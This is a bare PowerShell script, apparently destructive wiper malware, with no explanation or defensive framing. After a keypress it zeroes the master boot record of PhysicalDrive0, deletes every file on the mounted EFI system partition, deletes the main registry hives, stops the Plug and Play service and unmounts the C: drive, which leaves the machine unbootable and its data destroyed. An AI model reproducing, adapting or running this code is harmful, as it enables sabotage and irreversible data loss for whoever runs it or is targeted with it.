$null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
$disk = "\\.\PhysicalDrive0"
$bytes = New-Object byte[](512)
try {
    $stream = [System.IO.File]::Open($disk, [System.IO.FileMode]::Open, [System.IO.FileAccess]::ReadWrite)
    $stream.Position = 0
    $stream.Write($bytes, 0, 512)
} catch {
    Write-Host "Error writing to disk: $_"
} finally {
    if ($stream) { $stream.Close() }
}
cmd /c "mountvol S: /s"
cmd /c "del /f /s /q S:*.* > NUL 2>&1"
cmd /c "reg delete HKLM /f"
cmd /c "reg delete HKCC /f"
cmd /c "reg delete HKU /f"
cmd /c "reg delete HKCR /f"
cmd /c "reg delete HKCU /f"
Stop-Service -Name PlugPlay -Force -ErrorAction SilentlyContinue
mountvol C: /d
